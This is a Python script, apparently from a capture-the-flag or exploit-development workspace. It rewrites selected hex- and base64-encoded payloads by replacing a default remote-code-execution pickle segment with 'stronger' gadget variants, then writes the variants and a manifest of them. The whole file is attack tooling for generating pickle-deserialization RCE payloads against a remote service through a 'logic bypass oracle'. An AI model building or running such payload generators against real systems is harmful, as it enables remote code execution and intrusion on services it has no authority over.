#!/usr/bin/env python3
"""Replace default RCE segments in selected b64 payloads with stronger variants."""
from __future__ import annotations

import base64
import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "selected-rce-variant-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def latest(path_glob: str) -> Path:
    paths = sorted(HERE.glob(path_glob))
    if not paths:
        raise SystemExit(f"no files match {path_glob}")
    return paths[-1]


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def main() -> int:
    oracle = load_oracle()
    selected_manifest_path = latest("selected-b64-payloads/*/manifest.json")
    selected_manifest = json.loads(selected_manifest_path.read_text(encoding="utf-8"))
    latest_rce_dir = sorted((HERE / "rce-gadget-output").glob("*/remote_flag"))
    if not latest_rce_dir:
        raise SystemExit("no rce-gadget-output remote_flag dir found; run rce_gadget_variant_lab.py first")
    latest_rce_dir = latest_rce_dir[-1]
    source_rce_dirs = [latest_rce_dir]
    latest_manual_dir = sorted((HERE / "manual-minimal-gadget-output").glob("*/remote_flag"))
    if latest_manual_dir:
        source_rce_dirs.append(latest_manual_dir[-1])
    variant_b64_files = []
    for source_dir in source_rce_dirs:
        variant_b64_files.extend(sorted(source_dir.glob("*.b64.txt")))

    default_rce_b64 = base64.b64encode(oracle.rce_pickle(oracle.SAMPLES[5]))
    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)

    generated = []
    for rec in selected_manifest["selected"]:
        if rec.get("loader_target") != "rce":
            continue
        body = (HERE / rec["selected_file"]).read_bytes()
        inner = binascii.unhexlify(body)
        if default_rce_b64 not in inner:
            continue
        for variant_path in variant_b64_files:
            variant_name = variant_path.stem.replace(".b64", "")
            variant_b64 = variant_path.read_bytes().strip()
            new_inner = inner.replace(default_rce_b64, variant_b64)
            new_body = binascii.hexlify(new_inner)
            label = safe(f"{len(generated):03d}_{variant_name}_{rec['verifier_decoder']}__{rec['loader_decoder']}__{rec['label']}.bak")
            dst = payload_dir / label
            dst.write_bytes(new_body)
            new_rec = dict(rec)
            new_rec["loader_target"] = "rce_variant"
            new_rec["rce_variant"] = variant_name
            new_rec["selected_file"] = str(dst.relative_to(HERE))
            new_rec["body_len"] = len(new_body)
            new_rec["body_sha256"] = hashlib.sha256(new_body).hexdigest()
            generated.append(new_rec)

    manifest = {
        "source_selected_manifest": str(selected_manifest_path.relative_to(HERE)),
        "source_rce_dir": str(latest_rce_dir.relative_to(HERE)),
        "source_rce_dirs": [str(path.relative_to(HERE)) for path in source_rce_dirs],
        "selected_count": len(generated),
        "selected": generated,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = [
        "# selected_rce_variant_payloads",
        "",
        f"source_selected_manifest: `{selected_manifest_path.relative_to(HERE)}`",
        f"source_rce_dirs: `{[str(path.relative_to(HERE)) for path in source_rce_dirs]}`",
        f"selected_count: {len(generated)}",
        "",
    ]
    for rec in generated[:80]:
        lines.append(
            f"- variant=`{rec['rce_variant']}` verifier=`{rec['verifier_decoder']}` "
            f"loader=`{rec['loader_decoder']}` file=`{rec['selected_file']}`"
        )
    (out_dir / "manifest.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    return 0 if generated else 1


if __name__ == "__main__":
    raise SystemExit(main())
